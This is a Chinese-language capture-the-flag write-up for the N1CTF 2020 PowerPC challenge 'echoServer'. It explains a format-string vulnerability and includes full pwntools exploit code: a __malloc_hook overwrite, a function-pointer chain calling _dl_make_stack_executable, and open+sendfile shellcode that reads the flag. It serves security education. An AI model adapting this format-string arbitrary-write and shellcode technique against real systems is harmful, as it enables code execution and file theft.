# echoServer Writeup

## 题目信息
- 比赛：N1CTF 2020
- 类别：pwn
- 附件：`pwn22`（单个二进制）
- 远程：`nc target 13337`，容器内通过 `socat ... EXEC:qemu-ppc ./pwn22` 启动
- Flag 文件：容器工作目录下的 `flag`

## 二进制分析

`pwn22` 是一个 **32-bit big-endian PowerPC ELF**，**静态链接 glibc**，且被 strip 过：

```
ELF 32-bit MSB executable, PowerPC, statically linked
e_machine = 0x14 (EM_PPC),  big-endian
e_entry   = 0x100002ec
程序头:
  LOAD r-x  vaddr 0x10000000 .. 0x10083101   (代码 + rodata)
  LOAD rw-  vaddr 0x1009faec .. 0x100a1adc   (data/bss/got)
```

容器里用 `qemu-ppc`（user-mode）跑，因此：
- **无 ASLR、无 PIE**（qemu-usermode 下地址固定）。
- **qemu-ppc 不强制 NX**（作者自述："the qemu don't have nx either in system mode. It can jump to shellcode directly"），所以即使 shellcode 落在 `.bss` 也能直接执行。作者的 exp 仍然包含了一步"绕过 NX"的 `_dl_make_stack_executable`，作为预期解法。

程序逻辑非常简单：打印 `N1 echoserver ver0.01` / `launch......`，然后 `read` 一段输入（约 `0x1a4`/420 字节），**直接把用户输入原样传给 `printf`**（格式化字符串漏洞），最后打印 `test finish`。

本地验证格式化字符串偏移（`qemu-ppc ./pwn22`）：

```
$ printf 'AAAA.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p\n' | qemu-ppc ./pwn22
N1 echoserver ver0.01
launch......
AAAA.0x407ff7ec.0x1a4.0x407ff9e8.0x20.0xffffffc0.(nil).(nil).(nil).(nil).(nil).(nil).(nil).0x41414141.0x2e25702e...
test finish
```

`%13$p == 0x41414141` → **用户输入缓冲区从 printf 的第 13 个参数开始**（即我们写入的地址/数据从 `%13$` 起可控）。`%2$p == 0x1a4` 正是 `read` 的长度参数。

## 利用思路（官方解法）

来源：Nu1L 官方 writeup（`N1CTF2020 Writeup By Nu1L.pdf` 中 `Echoserver` 章节）。

题目灵感来自 CVE-2017-6736（用 snmp 往内存里写 shellcode），最后落到 **格式化字符串任意写**。整体链路：

1. 用格式化字符串把 `__malloc_hook` 改成 `0x10067140`。
2. `0x10067140` 是 glibc 内一个 **"依次调用函数指针表"** 的函数：它从 `0x1009FB00` 开始向下逐个读取函数指针并 `bctrl` 调用，直到遇到 `-1` 哨兵。
3. 因此我们事先把指针表写成：
   - `0x1009FB00 = _dl_make_stack_executable (0x10053D70)` —— 第 1 个被调用
   - `0x1009FAFC = shellcode 地址 (0x100A1000)` —— 第 2 个被调用
   - 再下一个保持 `-1` 停止
4. 把 `__stack_prot` (`0x1009FF88`) 写成 `7`（`RWX`），供 `_dl_make_stack_executable` 把栈 mprotect 成可执行。
5. 把 `"flag"` 字符串写到 `0x100A0000`（`.data`），把 orw shellcode 写到 `0x100A1000`（`.bss`）。
6. 用一个超大的 `%<大数>x`（addon）让 `printf` 在格式化输出时调用 `malloc(<大数>)`，从而触发 `__malloc_hook → 0x10067140`：
   - 先调用 `_dl_make_stack_executable`（预期 NX 绕过），
   - 再跳到 `0x100A1000` 执行 shellcode。
7. shellcode 用 **open + sendfile** 做 orw，把 `flag` 文件内容打到 stdout。

> 说明：`qemu-ppc` 不强制 NX，shellcode 写在 `.bss` 也能直接执行；`_dl_make_stack_executable` 那一步在 user-mode 下不是必须的，但属于作者的预期解法，保留无妨。

### 关键地址（静态链接、固定地址）

| 符号 / 用途 | 地址 |
|---|---|
| `__malloc_hook` | `0x100A0E10` |
| `__stack_prot` | `0x1009FF88` |
| 函数指针表遍历器（call pointers consecutively） | `0x10067140` |
| `_dl_make_stack_executable` | `0x10053D70` |
| 指针表第 1 项 | `0x1009FB00` |
| 指针表第 2 项 | `0x1009FAFC` |
| 写 `"flag"` 字符串处（`.data`） | `0x100A0000` |
| 写 shellcode 处（`.bss`） | `0x100A1000` |
| 格式串输入起点（printf 偏移） | `13` |

### 函数指针表遍历器（`0x10067140`）反汇编

```asm
stwu  r1,-0x10(r1)
stw   r31,0xc(r1)
lis   r31,0x100a
addi  r31,r31,-0x4fc      ; r31 = 0x1009FB04
lwz   r9,-4(r31)          ; r9 = *(0x1009FB00)  <- 第1个函数指针
cmpwi cr7,r9,-1
bt    4*cr7+eq,epilogue   ; 遇 -1 结束
...
loop:
  mtctr r9
  bctrl                 ; 调用 *r9
  lwzu  r9,-4(r31)      ; 下一个指针 (0x1009FAFC, 0x1009FAF8, ...)
  cmpwi cr7,r9,-1
  bf    4*cr7+eq,loop   ; 不是 -1 就继续
epilogue: ...
```

### orw shellcode（PowerPC，open + sendfile）

注意 **PPC 的 syscall 号与 x86 不同**：`SYS_open=5`、`SYS_sendfile=186`。`sc` 指令触发系统调用，syscall 号放 `r0`，参数依次 `r3,r4,r5,r6,...`。

```asm
lis  r3,0x100a     ; r3 = 0x100a0000 -> 指向写好的 "flag" 字符串
li   r0,5          ; SYS_open
li   r4,0          ; O_RDONLY
sc                 ; open("flag", 0) -> fd in r3
li   r5,0
mr   r4,r3         ; r4 = fd (in_fd)
li   r3,1          ; r3 = 1 (stdout, out_fd)
li   r0,186        ; SYS_sendfile
li   r6,0x100      ; count
sc                 ; sendfile(1, fd, NULL, 0x100) -> flag 输出到 stdout
```

## 完整 EXP

下面是官方 exp（基于 `pwntools`，`context.arch='powerpc'`），关键偏移与地址均已对照本地 `pwn22` 验证。它依赖一个格式化字符串任意写辅助类 `fmt_attack.py`（把若干 `(value, addr)` 写请求排序、去重、生成 `%hn` 串）。

`fmt_attack.py`：

```python
from pwn import *
arch = 32

class FmtChunkW:
    def __init__(self, value, address, write_len=2):
        self.__write_value = value
        self.__write_address = address
        self.__write_len = write_len
    def get_format(self, index, last_len):
        write_len = self.__write_value - last_len
        if write_len < 0:
            raise ValueError
        if write_len <= 4:
            format_str = 'a' * write_len
        else:
            format_str = '%' + str(write_len) + 'c'
        format_str += '%' + str(index) + '$'
        if self.__write_len == 2:
            format_str += 'hn'
        elif self.__write_len == 1:
            format_str += 'hhn'
        elif self.__write_len == 4:
            format_str += 'n'
        return format_str, str(self)
    def __int__(self):
        return int(self.__write_value)
    def __str__(self):
        if arch == 64:
            return p64(self.__write_address)
        if arch == 32:
            return p32(self.__write_address)
        return None

class Payload:
    def __init__(self, index, addon=''):
        self.__index = index            # 输入起点偏移 + addon 占的 word 数 = 13 + 3 = 16
        self.__payload = ''
        self.__chunk_list = []
        self.__addon = addon
    def add_write_chunk(self, value, address, write_len=int(arch/8), is_raw_length=False):
        if write_len == 1 or write_len == 2:
            self.__chunk_list.append(FmtChunkW(value, address, write_len=write_len))
        elif write_len == 4:
            if is_raw_length:
                self.__chunk_list.append(FmtChunkW(value, address, write_len=write_len))
            else:                        # 4 字节拆成两个 2 字节 %hn
                self.__chunk_list.append(FmtChunkW(value >> 16, address+2))
                self.__chunk_list.append(FmtChunkW(value & 0xffff, address))
        elif write_len == 8:
            for i in range(4):
                self.__chunk_list.append(FmtChunkW((value >> (i*16)) % 0x10000, address + i*2))
    def get_payload(self):
        self.__chunk_list.sort(cmp=lambda a, b: int(a) - int(b))
        guess_length = len(self.__chunk_list) * 12
        guess_index = int(guess_length * 8 / arch) + 1
        while True:
            if guess_index < 0:
                exit(0)
            s = self.gen_string(guess_index)
            if 'Z' * int(arch / 8) in s:
                guess_index -= 1
            else:
                return s
    def gen_string(self, start_index):
        last_value = 0
        format_string = ''
        address_string = ''
        for i in self.__chunk_list:
            f, a = i.get_format(self.__index + start_index + self.__chunk_list.index(i), last_value)
            format_string += f
            address_string += a
            last_value = int(i)
        return format_string.ljust(start_index * int(arch / 8), 'Z') + self.__addon + address_string
```

`exp.py`（本地：`p = process(['qemu-ppc', './pwn22'])`；远程：`p = remote('target', 13337)`）：

```python
from pwn import *
from fmt_attack import Payload

# p = process(['qemu-ppc', './pwn22'])
p = remote('target', 13337)
context.arch = 'powerpc'

# PPC 大端 -> pwntools 默认小端，需要把"目标地址"转成大端 4 字节串放在输入里
def small2big(a):
    return u32(p32(a), endian='big')

# addon: 一个超大的 %<N>x，让 printf 内部 malloc(N)，触发 __malloc_hook
# N 取 0x1009FF80-0x20，使传给 malloc 的 r3 落在 __stack_prot 附近，交给 _dl_make_stack_executable
a = Payload(13 + 3, addon=('%' + str(0x1009FF80 - 0x20) + 'x').ljust(12, 'b'))

def add_big_endian(value, addr):
    # 用两次 2 字节 %hn 写一个大端 4 字节值
    a.add_write_chunk(value >> 16, small2big(addr), write_len=2)
    a.add_write_chunk(value & 0xffff, small2big(addr + 2), write_len=2)

# 1) __malloc_hook -> 0x10067140 (依次调用函数指针表)
add_big_endian(0x10067140, 0x100A0E10)

# 2) __stack_prot = 7 (RWX)，供 _dl_make_stack_executable 使用
a.add_write_chunk(7, small2big(0x1009FF88), write_len=4, is_raw_length=True)

# 3) 函数指针表：先 _dl_make_stack_executable，再 shellcode 地址
add_big_endian(0x10053D70, 0x1009FB00)   # 第 1 项
add_big_endian(0x100A1000, 0x1009FAFC)   # 第 2 项

# 4) 在 0x100A0000 写 "flag" 字符串
add_big_endian(u32('flag', endian='big'), 0x100A0000)

# 5) 在 0x100A1000 写 orw shellcode (open + sendfile)
sc = asm('lis r3,0x100a; li r0,5; li r4,0; sc; li r5,0; mr r4,r3; li r3,1; li r0,186; li r6,0x100; sc')
for i in range(0, len(sc), 4):
    add_big_endian(u32(sc[i:i+4], endian='big'), 0x100A1000 + i)

payload = a.get_payload()
p.send(payload)
p.interactive()
```

成功后 stdout 会直接打印出 `flag` 文件内容，形如 `flag{***REDACTED***}`（此处为 ***REDACTED***）。

## 注意事项 / 踩坑

- **架构**：是 **PowerPC 32-bit big-endian**，不是 x86。`pwntools` 要 `context.arch='powerpc'`，`asm`/`p32` 默认小端，往输入里塞地址时要用大端（exp 里用 `small2big` 把目标地址转成大端 4 字节串）。
- **格式串偏移 = 13**：`%13$p` 返回输入前 4 字节。构造 payload 时 addon 占 3 个 word（12 字节），所以地址区从第 `13+3=16` 个参数开始（`Payload(13+3, ...)`）。
- **读入上限 ~0x1a4 (420) 字节**：payload 要尽量紧凑；官方 exp 的 `%hn` 写法正好塞得下。
- **syscall 号**：PPC 下 `open=5`、`sendfile=186`（不要套用 x86 的号）。也可改用 `read`/`write`，但 `sendfile` 一步到位更省字节。
- **NX**：`qemu-ppc` user-mode 不强制 NX，shellcode 放 `.bss`(`0x100A1000`) 直接可执行；`_dl_make_stack_executable` 是预期 NX 绕过步骤，user-mode 下非必需但保留不影响成功。
- **flag 文件名**就是 `flag`，位于程序工作目录，shellcode 里 `open("flag",0)` 即可。

## 参考资料
- Nu1L 官方 writeup：`N1CTF2020 Writeup By Nu1L.pdf`（`Echoserver` 章节，含 `fmt_attack.py` 与 `exp.py`）。
- r3kapig N1CTF 2020 writeup：https://r3kapig.com/writeup/20201020-n1ctf/